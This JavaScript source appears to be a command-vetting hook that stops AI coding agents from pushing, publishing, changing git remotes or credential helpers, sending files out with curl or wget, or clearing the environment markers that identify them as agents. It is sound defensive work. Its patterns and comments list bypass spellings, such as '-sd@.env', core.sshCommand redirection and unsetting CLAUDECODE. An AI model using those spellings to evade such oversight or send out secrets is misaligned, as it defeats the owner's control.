	// Hold kit.role writes via git -c, git config (non-read), or git clone -c/--config so tools cannot mark a checkout as a release copy.
	const mentionsKitRole = (w) => /(?:^|=|-c)kit\.role(?:=|$)/.test(w);
	let rawPreRole = false;
	let rawPostRole = false;
	if (rForms.length && (subWord === 'config' || subWord === 'clone' || subWord === undefined)) {
		const subRe = subWord ? new RegExp(`\\b${subWord}\\b`, 'i') : null;
		for (const rf of rForms) {
			const idx = subRe ? rf.search(subRe) : -1;
			if (idx < 0) { if (rawKitRoleMatch(rf)) rawPreRole = true; }
			else {
				if (rawKitRoleMatch(rf.slice(0, idx))) rawPreRole = true;
				if (rawKitRoleMatch(rf.slice(idx + subWord.length))) rawPostRole = true;
			}
		}
	}
	if (rawPreRole || words.slice(0, at).some(mentionsKitRole)) return 'git with its kit.role changed';
	if (subWord === 'config' && (rawPostRole || args.some(mentionsKitRole)) && !configReadOnly(args, false)) return 'git with its kit.role changed';
	if (subWord === 'clone' && (rawPostRole || args.some(mentionsKitRole))) return 'git with its kit.role changed';
	return '';
}

function gitOutward(words, start, written, read = {}) {
	// An alias defined on the command line can stand for anything, push included.
	const at = gitSubAt(words, start);
	for (let i = start; i < at; i++) if (words[i] === '-c' && (words[i + 1] ?? '').startsWith('alias.')) return 'git with an inline alias';
	const sub = words[at];
	const quoted = read.quoted || [];
	const double = read.double || [];
	const cDirValues = new Set();
	for (let k = start; k < at; ) {
		if ((written || words)[k] === '-C' && k + 1 < at) cDirValues.add(k + 1);
		k += GIT_VALUE_OPTIONS.has(words[k]) ? 2 : 1;
	}
	// Only a single-quoted word is inert; a double-quoted one still expands $ and a backtick. The value of a commit or
	// tag message or file option is text, whatever it holds.
	// A left-to-right walk of the argv, stopping at --: a word is a message or file value only when an -m, -F, --message
	// or --file takes it (apart, attached or after =, or in a cluster ending in m or F); a word another option takes is
	// never read as an option, so -m -m "$X" leaves "$X" a plain word.
	const consumers = new Set();
	if (sub === 'commit' || sub === 'tag') {
		const argv = (written || words).slice(at + 1);
		// git takes a unique prefix of a long option; one that is unknown or ambiguous ends every exemption after it,
		// since the walk cannot tell whether it takes the next word.
		const LONG_TAKES = new Set(['message', 'file', 'author', 'date', 'cleanup', 'template', 'reuse-message', 'reedit-message', 'fixup', 'squash', 'trailer', 'pathspec-from-file', 'local-user', 'sort', 'format', 'contains', 'no-contains', 'points-at', 'merged', 'no-merged']);
		const LONG_FLAGS = ['all', 'interactive', 'patch', 'edit', 'no-edit', 'amend', 'no-verify', 'verify', 'no-post-rewrite', 'include', 'only', 'signoff', 'no-signoff', 'verbose', 'no-verbose', 'quiet', 'dry-run', 'short', 'branch', 'porcelain', 'long', 'null', 'reset-author', 'allow-empty', 'allow-empty-message', 'status', 'no-status', 'gpg-sign', 'no-gpg-sign', 'untracked-files', 'sign', 'no-sign', 'annotate', 'force', 'delete', 'list', 'create-reflog', 'no-create-reflog', 'ignore-case', 'omit-empty', 'no-column', 'no-color', 'color', 'column', 'mailmap', 'no-mailmap'];
		const LONG_ALL = [...LONG_TAKES, ...LONG_FLAGS];
		for (let k = 0; k < argv.length; k++) {
			const w = argv[k];
			if (w === '--') break;
			if (/^--/.test(w)) {
				const eq = w.indexOf('=');
				const name = (eq < 0 ? w : w.slice(0, eq)).slice(2);
				const hits = LONG_ALL.includes(name) ? [name] : LONG_ALL.filter((n) => name !== '' && n.startsWith(name));
				if (hits.length !== 1) break;
				const exact = hits[0] === name && /^(message|file)$/.test(name);
				if (eq >= 0) { if (exact) consumers.add(k); } else if (LONG_TAKES.has(hits[0])) {
					if (exact) consumers.add(k + 1);
					k++;
				}
			} else if (/^-[A-Za-z]/.test(w)) {
				for (let j = 1; j < w.length; j++) {
					if (!'mFcCtuS'.includes(w[j])) continue;
					const kind = w[j];
					if (j + 1 < w.length) { if (kind === 'm' || kind === 'F') consumers.add(k); } else if (kind !== 'S') { if (kind === 'm' || kind === 'F') consumers.add(k + 1); k++; }
					break;
				}
			}
		}
	}
	const messageValue = (k) => consumers.has(k);
	// i is the word's index in the whole argv. A PowerShell message or -C value never gets the bash $ exemption (K501).
	// K515: git -C before the subcommand names a directory; exempt only a double-quoted non-bare Bash word with no $(...) or backtick.
	const builtAt = (w, i) => {
		const q = quoted[i] === true;
		if (/[$`]/.test(w)) {
			if (q && double[i] !== true) return false;
			const bashDoubleOnly = q && read.bare?.[i] !== true && !/\$\(|`/.test(w) && read.ps !== true;
			return !(bashDoubleOnly && (cDirValues.has(i) || (sub !== undefined && messageValue(i - at - 1))));
		}
		return (!q && !/^--(format|pretty|date)=/.test(w) && /%[^%\s]+%/.test(w)) || (!q && read.ps === true && w.startsWith('@'));
	};
	if (sub === undefined) {
		const hooks = gitHooksOff(words, start, at, read.raw || '', read.tool || '');
		if (hooks) return hooks;
		if (words.slice(start, at).some((w, k) => builtAt(w, start + k)) || (read.ps === true && read.paren === true)) return 'git with an option word built at run time';
		return '';
	}
	// A subcommand built at run time ($(echo push), ${SUB}, a backtick span) may be push: the safe side (T1).
	if (/[$`%]/.test(sub)) return 'git with a subcommand built at run time';
	const hooks = gitHooksOff(words, start, at, read.raw || '', read.tool || '');
	if (hooks) return hooks;
	if (sub === 'ls-remote') {
		const held = lsRemoteHold(words.slice(at + 1));
		if (held) return held;
	}
	// A read that writes a file anywhere or runs a program (--output, grep's -O pager, an external diff or textconv)
	// is no read: the allow list lets git diff, log and show run without a prompt, so these spellings are held (T2).
	// The words are read in lower case, so grep's -O (a pager, alone or in a cluster) is read from the words as written:
	// -o (only the match) prints and runs nothing.
	// git takes any unambiguous prefix of a long option, so --op, --open-files-in-pa, --ext and --outp name these too; a
	// prefix of four or more characters is held. --text is a plain diff option of its own.
	const runsProgram = (w) => { const name = w.split('=')[0]; return name !== '--text' && name.length >= 4 && ['--output', '--open-files-in-pager', '--ext-diff', '--textconv'].some((o) => o.startsWith(name)); };
	if (words.slice(at + 1).some((w) => /^(--output(=|$)|--open-files-in-pager|--ext-diff$|--textconv$)/.test(w) || runsProgram(w)) || (sub === 'grep' && (written || words).slice(at + 1).some((w) => /^-[A-Za-z]*O/.test(w)))) return 'git that writes a file or runs a program';
	// K503: a word before the subcommand (git -c "$X" status) is read the same way as one after it.
	if (words.slice(start, at).some((w, k) => builtAt(w, start + k)) || words.slice(at + 1).some((w, k) => builtAt(w, at + 1 + k)) || (read.ps === true && read.paren === true)) return 'git with an option word built at run time';
	// Where origin points decides where a feature-branch push goes without a yes, so moving it is held (T1).
	const after = words.slice(at + 1).filter((w) => !w.startsWith('-'));
	if (sub === 'remote' && ['add', 'set-url', 'rename', 'set-head', 'remove', 'rm'].includes(after[0])) return 'git with its remote changed';
	// The local origin/HEAD names the default branch the pre-push hook holds when the remote names none (K29).
	if ((sub === 'symbolic-ref' || sub === 'update-ref') && after.some((w) => /^refs\/remotes\/[^/]+\/head$/i.test(w))) return 'git with its remote changed';
	// A remote's push refspec decides which branch a bare git push lands on (remote.origin.push HEAD:main), so it is
	// held with the url (the 1.25.0 sweep).
	// What carries the push decides where it lands too (the 1.29.0 sweep: core.sshCommand sent a push to another
	// host with origin's URL untouched): the ssh command, a proxy, the certificate check, the credential helper.
	const remoteKey = (w) => /^(remote\.[^=]*\.(url|pushurl|push|proxy|vcs)|url\.[^=]*\.(insteadof|pushinsteadof)|core\.(sshcommand|gitproxy|askpass)|ssh\.variant|https?\.([^=]*\.)?(proxy|sslverify|sslcainfo|sslcapath|sslcert|sslkey|extraheader|cookiefile)|credential\.([^=]*\.)?helper|protocol\.[^=]*\.allow)(=|$)/.test(w);
	if (words.slice(start, at).some(remoteKey)) return 'git with its remote changed';
	if (sub === 'config' && words.slice(at + 1).some(remoteKey) && !words.slice(at + 1).some((w) => /^(--get|--get-all|--get-regexp|--list|-l|get|list)$/.test(w))) return 'git with its remote changed';
	if (GIT_OUTWARD.has(sub)) return 'git ' + sub;
	if (GIT_NESTED_PUSH.has(sub) && words.slice(at + 1).includes('push')) return 'git ' + sub + ' push';
	const verb = Object.hasOwn(GIT_BRIDGES, sub) ? words.slice(at + 1).find((w) => GIT_BRIDGES[sub].includes(w)) : undefined;
	if (verb) return 'git ' + sub + ' ' + verb;
	return '';
}

function ghApiWrites(words, start) {
	for (let i = start; i < words.length; i++) {
		const word = words[i];
		let method = '';
		if (word === '-x' || word === '--method') method = words[i + 1] ?? '';
		else if (word.startsWith('--method=')) method = word.slice('--method='.length);
		else if (word.startsWith('-x')) method = word.slice(2);
		// Fields and an input body turn a gh api call into a POST unless a method says otherwise.
		else if (['-f', '--field', '--raw-field', '--input'].some((flag) => word.startsWith(flag))) return true;
		if (method && method !== 'get') return true;
	}
	return false;
}

// npm publish, pnpm publish, yarn npm publish: a registry write among the first two subcommand words.
// An option's value may sit before the subcommand (npm --otp 1 publish), so a write word anywhere counts; asking on a
// package that happens to share the name is the safe side. npm (nopt) reads its flags in order and the last one wins;
// it drops extra dashes, flips the value on each no- in any case, takes a unique abbreviation (--dry), and reads no
// flag after --. So a dry run counts only when the last word that sets it is exactly --dry-run (not followed by
// false) or --dry-run=true; any other word that may set it leaves the command a real write.
function registryWrite(words, start) {
	const rest = words.slice(start);
	let dry = false;
	for (let i = 0; i < rest.length; i++) {
		const w = rest[i];
		if (w === '--') break;
		if (!w.startsWith('-')) continue;
		// npm reads a flag's name as written: --DRY-RUN is an unknown setting, not a dry run (the 1.23.0 sweep).
		let name = w.replace(/^-+/, '').split('=')[0];
		while (/^no-/i.test(name)) name = name.slice(3);
		if (name.length < 2 || !'dry-run'.startsWith(name)) continue;
		// After an option that may take a value (--registry --dry-run), --dry-run is that value, not a flag.
		const prev = rest[i - 1] ?? '';
		const taken = prev.startsWith('-') && !prev.includes('=') && !NPM_FLAGS.has(prev);
		if (w === '--dry-run') dry = !taken && !/^(false|0|no)$/i.test(rest[i + 1] ?? '');
		else dry = /^--dry-run=(true|1|yes)$/.test(w);
	}
	if (dry) return '';
	const hit = rest.find((w) => REGISTRY_WRITES.has(w.toLowerCase()));
	return hit ? 'a package ' + hit : '';
}

// The words as written: curl's flags are case-sensitive (-F is a form, -f is --fail; -I is HEAD, -i is headers).
function httpWrite(name, words) {
	const curl = name.startsWith('curl');
	// curl's -K / --config reads its options, a body included, from a file (the 1.25.0 sweep).
	if (curl && words.some((w) => /^(-[A-Za-z0-9]*K|--config(=|$))/.test(w))) return 'an HTTP request with options from a file';
	// Options that read a file into the request (a header, a query or a variable from @file), and wget's list of
	// addresses from a file.
	// Any value curl reads from @file, whatever option holds it (-H @f, -sH@f, --proxy-header=@f), and wget's commands
	// and options from a file or the command line (-e, --execute, --config).
	if (curl && words.some((w) => /^--(url-query|variable|expand-[\w-]+)(=|$)/.test(w) || /^(@|-[A-Za-z0-9]*@|--[\w-]+=@)/.test(w))) return 'an HTTP request that reads a file';
	// wget, like getopt, takes any start of a long option's name (--exec, --conf, --post-f).
	const WGET_READS = ['input-file', 'execute', 'config', 'post-file', 'post-data', 'body-file', 'body-data'];
	const wgetLong = (w) => { const n = w.slice(2).split('=')[0].toLowerCase(); return n.length >= 2 && WGET_READS.some((o) => o.startsWith(n)); };
	if (/^wget/.test(name) && words.some((w) => /^-[A-Za-z0-9]*[ie]/.test(w) || (w.startsWith('--') && wgetLong(w)))) return 'an HTTP request that reads a file';
	for (let i = 0; i < words.length; i++) {
		const w = words[i];
		const lower = w.toLowerCase();
		let method = '';
		// curl clusters short flags (-sX POST, -sd x): a cluster holding d, F or T sends a body, X names a method. A
		// letter read from an attached value can only add an ask. PowerShell binds a value with a colon (-Method:Post)
		// and takes a unique prefix of a parameter (-Bo, -InF).
		// The cluster's letters end at its first sign: -sT.env is -s -T .env and -sd@.env is -s -d @.env (T1: both passed).
		const cluster = curl && /^-[A-Za-z0-9]/.test(w) ? w.slice(1).match(/^[A-Za-z0-9]*/)[0] : '';
		// -B alone is a prefix too: Body is the only parameter of either cmdlet that starts with B.
		const ps = lower.match(/^-(me(?:t(?:h(?:o(?:d)?)?)?)?|b(?:o(?:d(?:y)?)?)?|inf(?:i(?:l(?:e)?)?)?)(?::(.*))?$/);
		if (cluster.includes('X')) method = cluster.slice(cluster.indexOf('X') + 1) || (words[i + 1] ?? '');
		else if (cluster && /[dFT]/.test(cluster)) return 'an HTTP write';
		else if (lower === '--request' || lower === '--method') method = words[i + 1] ?? '';
		else if (ps && ps[1].startsWith('me')) method = ps[2] !== undefined ? ps[2] : (words[i + 1] ?? '');
		else if (ps) return 'an HTTP write';
		else if (/^--(request|method)=/.test(lower)) method = lower.slice(lower.indexOf('=') + 1);
		else if (curl && (/^-[dFT]/.test(w) || /^--(data(-[\w-]+)?|form(-string)?|upload-file|json)(=|$)/.test(lower))) return 'an HTTP write';
		else if (/^--(post|body)-(data|file)(=|$)/.test(lower)) return 'an HTTP write';
		if (method && !/^(get|head)$/i.test(method)) return 'an HTTP write';
	}
	return '';
}

// gh is read-only only for the subcommands listed; anything else (create, merge, edit, run, sync...) asks.
function ghOutward(words, start) {
	const named = [];
	for (let i = start; i < words.length && named.length < 2; i++) {
		if (words[i].startsWith('-')) {
			if (GH_VALUE_OPTIONS.has(words[i])) i++;
			continue;
		}
		named.push(i);
	}
	if (named.length === 0) return '';
	const group = words[named[0]];
	if (group === 'api') return ghApiWrites(words, named[0] + 1) ? 'gh api with a write method' : '';
	if (GH_READ_GROUPS.has(group)) return '';
	const sub = named.length > 1 ? words[named[1]] : undefined;
	if (sub !== undefined && GH_READ_SUBS.has(sub)) return '';
	return 'gh ' + group + (sub === undefined ? '' : ' ' + sub);
}

// #214 U7: the marker names come from one registry, agent-markers.json (toolMarkers, sessionMarkers), beside this file or,
// in the kit's own source, under user/kit-tools. The names below are the core floor: the registry only adds to them, so a
// rewritten file can never drop a marker. A registry that is a link, not a plain file, unreadable or not valid JSON throws
// here, the hook crashes and the call is refused; an absent one (a lone copy of this file) leaves the floor.
const TOOL_FLOOR = ['CLAUDECODE', 'AI_AGENT', 'ANTIGRAVITY_AGENT'];
const SESSION_FLOOR = ['CLAUDE_CODE_SESSION_ID', 'ANTIGRAVITY_CONVERSATION_ID', 'GROK_SESSION_ID'];
const WORKER_FLOOR = ['KIT_WORKER_JOB', 'KIT_WORKER_TREE', 'CLAUDE_CODE_REMOTE', 'CLAUDE_SESSION_INGRESS_TOKEN_FILE'];
function loadAgentMarkers() {
	const fail = (file, why) => new Error(`agent-markers.json cannot be trusted (${why}): ${file}`);
	const near = path.join(__dirname, 'agent-markers.json');
	const repoRoot = path.resolve(__dirname, '..', '..');
	const candidates = fs.existsSync(path.join(repoRoot, 'scripts', 'kit.mjs')) ? [near, path.join(repoRoot, 'user', 'kit-tools', 'agent-markers.json')] : [near];
	for (const file of candidates) {
		let st;
		try { st = fs.lstatSync(file); } catch (e) { if (e && e.code === 'ENOENT') continue; throw fail(file, `stat ${e && e.code}`); }
		if (st.isSymbolicLink() || !st.isFile()) throw fail(file, 'not a plain file');
		if (st.size > 4096) throw fail(file, 'too large');
		let doc;
		let fd = null;
		try {
			fd = fs.openSync(file, fs.constants.O_RDONLY | (fs.constants.O_NOFOLLOW || 0));
			if (!fs.fstatSync(fd).isFile()) throw new Error('not a plain file');
			doc = JSON.parse(fs.readFileSync(fd, 'utf8'));
		} catch (e) {
			throw fail(file, `read ${e && (e.code || e.message)}`);
		} finally {
			if (fd !== null) try { fs.closeSync(fd); } catch { /* ignore */ }
		}
		if (!doc || typeof doc !== 'object' || Array.isArray(doc)) throw fail(file, 'not an object');
		for (const k of ['toolMarkers', 'sessionMarkers', 'ciMarkers']) {
			if (!Array.isArray(doc[k]) || doc[k].length > 64 || !doc[k].every((n) => typeof n === 'string' && /^[A-Za-z_][A-Za-z0-9_]{0,63}$/.test(n))) throw fail(file, `bad ${k}`);
		}
		return doc;
	}
	return null;
}
const AGENT_REGISTRY = loadAgentMarkers();
// ciMarkers are never read here: `npm ci` and a commit message that says "ci: ..." must not read as clearing a marker.
const TOOL_NAMES = [...new Set([...TOOL_FLOOR, ...(AGENT_REGISTRY ? AGENT_REGISTRY.toolMarkers : [])])];
const SESSION_NAMES = [...new Set([...SESSION_FLOOR, ...(AGENT_REGISTRY ? AGENT_REGISTRY.sessionMarkers : [])])];
const ALL_MARKER_NAMES = [...TOOL_NAMES, ...SESSION_NAMES, ...WORKER_FLOOR].join('|');

// S23-4 (the 1.23.0 verify): the pre-push hook takes a shell without CLAUDECODE and AI_AGENT for the owner's own
// terminal, so naming either marker, clearing the whole environment, or a PowerShell removal on the Env: drive (by
// wildcard or filter, no full name in sight; the 1.24.0 sweep) or a .NET call that sets the environment is held.
// Reading Env: or setting $env:X is not.
function markersCleared(flat) {
	// An unset or env -u whose name is built at run time may name a marker (the 1.28.0 sweep): held.
	if (/\b(unset|export\s+-n|declare\s+\+x|typeset\s+\+x|local\s+\+x)\b[^;|&\n]*[$`]|--unset[= ][^;|&\n\s]*[$`]|\benv(\.exe)?\s+([^;|&\n]*\s)?-u\s*[^;|&\n\s]*[$`]/i.test(flat)) return true;
	const psClear = /(^|[^$\w])env:/i.test(flat) && /(^|[\s;|&(])(remove-item|ri|rm|del|erase|rd|rmdir|clear-item|cli)(\s|;|$)/i.test(flat);
	return new RegExp(`\\b(${ALL_MARKER_NAMES})\\b`, 'i').test(flat) || /\benv(\.exe)?\s+([^;|&\n]*\s)?(-i|--ignore-environment|-)(\s|$)/i.test(flat) || psClear || /\[(system\.)?environment\]::setenvironmentvariable/i.test(flat);
}

// K2 (the 1.27.0 sweep): a marker named only as a word a plain reader prints or searches for, or inside a commit
// message, clears nothing. The exemption holds only for a command with no way to clear or run anything: no setting,
// unsetting or env, no shell, eval or source, no Env: drive, and every command that names a marker a reader of it.
// The session-id names are markers too: a shell that sets one makes the next call read as another session (K493 group).
// T03 (#214): the owner's push marker is read the same way, so `grep KIT_OWNER_PUSH <file>` runs and every spelling that
// sets it (an assignment, export, env, a shell that runs the name) is still never by a tool.
const MARKER = new RegExp(`\\b(${ALL_MARKER_NAMES}|KIT_OWNER_PUSH)\\b`, 'i');
const EARLY_PUSH_SET = /\bKIT_CI_EARLY_PUSH\s*\+?=|env:KIT_CI_EARLY_PUSH\b|SetEnvironmentVariable[^;|&\n]*KIT_CI_EARLY_PUSH|\bprintf\b[^;|&\n]*-v\s*KIT_CI_EARLY_PUSH\b/i;
const GH_OVERRIDE_SET = /\b(GH_TOKEN|GH_HOST|GH_CONFIG_DIR)\s*\+?=|\b(unset|export\s+-n|declare\s+\+x|typeset\s+\+x|local\s+\+x)\b[^;|&\n]*\b(GH_TOKEN|GH_HOST|GH_CONFIG_DIR)\b|\benv(\.exe)?\s+([^;|&\n]*\s)?-u\s*(GH_TOKEN|GH_HOST|GH_CONFIG_DIR)\b|env:(GH_TOKEN|GH_HOST|GH_CONFIG_DIR)\b|SetEnvironmentVariable[^;|&\n]*(GH_TOKEN|GH_HOST|GH_CONFIG_DIR)|\bprintf\b[^;|&\n]*-v\s*(GH_TOKEN|GH_HOST|GH_CONFIG_DIR)\b/i;
const MARKER_READERS = new Set(['grep', 'egrep', 'fgrep', 'rg', 'findstr', 'select-string', 'sls', 'echo', 'printf', 'cat', 'type', 'get-content', 'gc', 'head', 'tail', 'git']);
function markerOnlyNamed(text, again = true) {
	// Read with git or gh written by its bare name, so a folder on its path (Git/cmd/git.exe) is not read as a shell.
	const canon = canonical(text);
	if (again && canon !== text) return markerOnlyNamed(canon, false);
	// Read as the shell reads it too (u"nset" is unset), and never with -v (printf -v sets a variable) or a redirect
	// (a reader writing the marker's name into a file, a profile among them): the 1.28.0 sweep.
	if (/(^|\s)-v\b|[<>]/.test(text) || markerOnlyNamed.strict(plainText(text, 'Bash').replace(/["']/g, ''))) return false;
	if (new RegExp(`\\b(${TOOL_NAMES.join('|')}|KIT_OWNER_PUSH)\\s*\\+?=`, 'i').test(text) || /\b(unset|export|declare|typeset|local|readonly|set|setx|env|exec|eval|source|iex|invoke-expression|xargs|sh|bash|zsh|dash|ksh|pwsh|powershell|cmd|start-process|saps|remove-item|ri|clear-item|cli|new-item|ni|set-item|si|set-content|sc|rv|remove-variable)(\.exe)?\b|env:|setenvironmentvariable|(^|[\s;|&(])\.\s|[`]|\$\(/i.test(text)) return false;
	if (new RegExp(`\\b(${[...SESSION_NAMES, ...WORKER_FLOOR].join('|')})\\s*\\+?=`, 'i').test(unquotedText(text, false))) return false;
	const segments = tokenize(joinContinuations(text));
	for (let s = 0; s < segments.length; s++) {
		const segment = segments[s];
		const words = segment.filter((w) => !w.redirect);
		if (!words.some((w) => MARKER.test(w.value))) continue;
		const name = programName(words[0]?.value || '');
		if (!MARKER_READERS.has(name)) return false;
		// Piped on, the name reaches the next program as data it may act on (python popping it from its environment): only
		// another reader may take it (the 1.28.0 sweep).
		for (let k = s; /^\|/.test(segments[k].end || '') && segments[k + 1]; k++) {
			if (!MARKER_READERS.has(programName(segments[k + 1].filter((w) => !w.redirect)[0]?.value || ''))) return false;
		}
		// In git, only inside the message given to -m or --message.
		if (name === 'git' && words.some((w, k) => MARKER.test(w.value) && !(k > 0 && /^(-m|--message)$/.test(words[k - 1].value)))) return false;
	}
	return true;
}

markerOnlyNamed.strict = (s) => /\b(unset|export|declare|typeset|local|readonly|set|setx|env|exec|eval|source|iex|invoke-expression|xargs|sh|bash|zsh|dash|ksh|pwsh|powershell|cmd|remove-item|clear-item|set-item|set-content|new-item|remove-variable)\b|env:|setenvironmentvariable/i.test(s);

// The curly and low quote marks (U+2018 to U+201F), several of which PowerShell reads as quotes.
const SMART_QUOTE = new RegExp(`[${String.fromCharCode(0x2018)}-${String.fromCharCode(0x201f)}]`);

// A command line with each quoted span cut to one placeholder, for a check on what the shell expands outside quotes.
// The whole text comes back where quoting cannot be placed by this reading: a here-document or here-string body, $'...',
// a PowerShell text with a quote mark outside ASCII, or a quote left open. A comment is kept as written.
function unquotedText(text, ps) {
	if (/<<|\$'|@["']/.test(text) || (ps && SMART_QUOTE.test(text))) return text;
	let out = '';
	let quote = '';
	let comment = false;
	for (let c = 0; c < text.length; c++) {
		const ch = text[c];
		const escapes = quote !== "'" && ch === (ps ? '`' : BACKSLASH);
		if (comment) {
			out += ch;
			comment = ch !== LF;
		} else if (quote) {
			if (escapes) c++;
			else if (ch === quote) quote = '';
		} else if (escapes) out += ch + (text[++c] ?? '');
		else if (ch === "'" || ch === '"') {
			quote = ch;
			out += 'Q';
		} else {
			comment = ch === '#' && (c === 0 || /[\s;|&(<]/.test(text[c - 1]));
			out += ch;
		}
	}
	return quote ? text : out;
}

// Every {...} span, nested ones included, that holds a comma or a range: {{},push} is a list around an empty pair.
function braceSpans(text) {
	const open = [];
	const spans = [];
	for (let c = 0; c < text.length; c++) {
		if (text[c] === '{') open.push(c);
		else if (text[c] === '}' && open.length) {
			const span = text.slice(open.pop(), c + 1);
			if (/,|\.\./.test(span)) spans.push(span);
		}
	}
	return spans;
}

// Split an unquoted command line at shell separators outside brace groups, so braces in an earlier non-git command
// do not trigger K493 on a plain git command after a ;, |, & or newline.
function unquotedCommands(text, ps) {
	const joined = joinContinuations(text);
	const u = unquotedText(joined, ps);
	const esc = ps ? '`' : BACKSLASH;
	const cmds = [];
	let cur = '';
	let depth = 0;
	for (let c = 0; c < u.length; c++) {
		const ch = u[c];
		if (ch === esc) { cur += ch + (u[++c] ?? ''); continue; }
		if (ch === '{') depth++;
		else if (ch === '}' && depth > 0) depth--;
		else if (depth === 0 && (ch === ';' || ch === '|' || ch === '&' || ch === LF)) { cmds.push(cur); cur = ''; continue; }
		cur += ch;
	}
	cmds.push(cur);
	return cmds;
}
function commandTexts(text, ps) {
	const joined = joinContinuations(text);
	if (/<<|\$'|@["']/.test(joined) || (ps && SMART_QUOTE.test(joined))) return [joined];
	const cmds = [];
	let cur = '';
	let quote = '';
	let depth = 0;
	let comment = false;
	for (let c = 0; c < joined.length; c++) {
		const ch = joined[c];
		const escapes = quote !== "'" && ch === (ps ? '`' : BACKSLASH);
		if (comment) { cur += ch; comment = ch !== LF; continue; }
		if (quote) {
			if (escapes) cur += ch + (joined[++c] ?? '');
			else { cur += ch; if (ch === quote) quote = ''; }
			continue;
		}
		if (escapes) { cur += ch + (joined[++c] ?? ''); continue; }
		if (ch === "'" || ch === '"') { quote = ch; cur += ch; continue; }
		if (ch === '#' && (c === 0 || /[\s;|&(<]/.test(joined[c - 1]))) { comment = true; cur += ch; continue; }
		if (ch === '{') depth++;
		else if (ch === '}' && depth > 0) depth--;
		else if (depth === 0 && (ch === ';' || ch === '|' || ch === '&' || ch === LF)) { cmds.push(cur); cur = ''; continue; }
		cur += ch;
	}
	cmds.push(cur);
	return cmds;
}

// The shell that reads a quoted string, by the last shell named in the words before it: its tool name, or the caller's
// when none is named. Only a string handed to PowerShell is one PowerShell must be able to read to its end.
function readerOf(before, tool) {
	// A quoted word names a shell only as the program itself: "bash" -c, after any NAME=value settings.
	const words = before.filter((w) => !w.redirect);
	const program = words.find((w) => !/^[A-Za-z_]\w*=/.test(w.value));
	const named = words.filter((w) => !w.quoted || w === program).map((w) => base(programName(w.value))).findLast((n) => /^(powershell|pwsh|sh|bash|zsh|dash|ksh)$/.test(n));
	const ps = named === 'powershell' || named === 'pwsh';
	return { tool: ps ? 'PowerShell' : named ? 'Bash' : tool, strict: ps };
}

// Split a command line at ; | & and newlines outside quotes (preserving commas so comma-bearing git config keys
// like includeIf.gitdir:a,b.path are checked before tokenize splits on commas).
function unsplitCommands(text, ps) {
	const joined = joinContinuations(text);
	const cmds = [];
	let cur = '';
	let quote = '';
	let comment = false;
	for (let c = 0; c < joined.length; c++) {
		const ch = joined[c];
		const escapes = quote !== "'" && ch === (ps ? '`' : BACKSLASH);
		if (comment) { cur += ch; comment = ch !== LF; continue; }
		if (quote) {
			if (escapes) cur += ch + (joined[++c] ?? '');
			else { cur += ch; if (ch === quote) quote = ''; }
			continue;
		}
		if (escapes) { cur += ch + (joined[++c] ?? ''); continue; }
		if (ch === "'" || ch === '"') { quote = ch; cur += ch; continue; }
		if (ch === '#' && (c === 0 || /[\s;|&(<]/.test(joined[c - 1]))) { comment = true; cur += ch; continue; }
		if (ch === ';' || ch === '|' || ch === '&' || ch === LF) { cmds.push(cur); cur = ''; continue; }
		cur += ch;
	}
	cmds.push(cur);
	return cmds.filter((s) => s.trim());
}

const SP_VALUE_FLAGS = new Set(['-workingdirectory', '-wd', '-windowstyle', '-verb', '-credential', '-redirectstandardinput', '-redirectstandardoutput', '-redirectstandarderror', '-environment']);
const SP_SWITCH_FLAGS = new Set(['-wait', '-nonewwindow', '-passthru', '-usenewenvironment', '-loaduserprofile']);
function startProcessCommand(segments, s) {
	const seg = segments[s].filter((w) => !w.redirect);
	const sp = seg.findIndex((w) => /^(start-process|saps)$/.test(base(programName(w.value))));
	if (sp < 0) return '';
	let prog = '';
	const argWords = [];
	let inArgs = false;
	const isFileFlag = (lo) => /^-f(?:i(?:l(?:e(?:p(?:a(?:t(?:h)?)?)?)?)?)?)?$/.test(lo);
	const isArgFlag = (lo) => /^-a(?:r(?:g(?:u(?:m(?:e(?:n(?:t(?:l(?:i(?:s(?:t)?)?)?)?)?)?)?)?)?)?)?$/.test(lo);
	for (let k = sp + 1; k < seg.length; k++) {
		const val = seg[k].value;
		const lo = val.toLowerCase();
		const colon = lo.indexOf(':');
		const flagName = colon >= 0 ? lo.slice(0, colon) : lo;
		if (isFileFlag(flagName)) {
			inArgs = false;
			prog = colon >= 0 ? val.slice(colon + 1) : (seg[++k]?.value ?? '');
			continue;
		}
		if (isArgFlag(flagName)) {
			inArgs = true;
			if (colon >= 0) argWords.push(val.slice(colon + 1));
			continue;
		}
		if (SP_VALUE_FLAGS.has(flagName)) {
			inArgs = false;
			if (colon < 0) k++;
			continue;
		}
		if (SP_SWITCH_FLAGS.has(flagName)) {
			inArgs = false;
			continue;
		}
		if (inArgs) {
			if (val !== '@') argWords.push(val);
			continue;
		}
		if (!prog && !val.startsWith('-')) { prog = val; continue; }
		if (prog && val !== '@') argWords.push(val);
	}
	if (segments[s].end === '(' && segments[s + 1]) {
		for (const w of segments[s + 1]) if (!w.redirect) argWords.push(w.value);
	}
	return prog && argWords.length ? `${prog} ${argWords.join(' ')}` : '';
}

// A printer or a search prints or matches its text. An unpiped one is not a command the shell runs. A pipe, a
// redirect, or printf -v still hands that text on, and a $( ) or a backtick inside it still runs.
const TEXT_PRINTERS = new Set(['echo', 'printf', 'write-host', 'write-output']);
const TEXT_SEARCHERS = new Set(['grep', 'egrep', 'fgrep', 'rg', 'findstr', 'select-string', 'sls']);
const FEEDS_ON = /[|<>(){}`]|\b(eval|iex|invoke-expression|source)\b|\$_\b/i;
const SEARCH_RUNS = /^(--pre|--hostname-bin|--o(p(e(n(-[\w-]*)?)?)?)?(=|$)|--ext-|--textc|-[A-Za-z]*O)/;
const SEARCH_ENV = /(?<![\w-])(GIT_PAGER|PAGER|GIT_EXTERNAL_DIFF|GIT_CONFIG_\w*|RIPGREP_CONFIG_PATH)\b/i;
function segmentFed(all) {
	return /^\|/.test(all.end || '') || all.some((word) => word.redirect);
}
function leadingCommandIndex(all) {
	for (let i = 0; i < all.length; i++) {
		if (all[i].redirect) continue;
		if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(all[i].value)) continue;
		return i;
	}
	return all.length;
}
function leadingBare(all) {
	const idx = leadingCommandIndex(all);
	return base(programName(all[idx]?.value || ''));
}
function plainPrinter(all, text) {
	if (segmentFed(all) || FEEDS_ON.test(text)) return false;
	const name = leadingBare(all);
	if (!TEXT_PRINTERS.has(name)) return false;
	if (name === 'printf' && all.some((word) => !word.redirect && (word.value === '-v' || /^-v\S/.test(word.value)))) return false;
	return true;
}
function plainSearcher(all, text) {
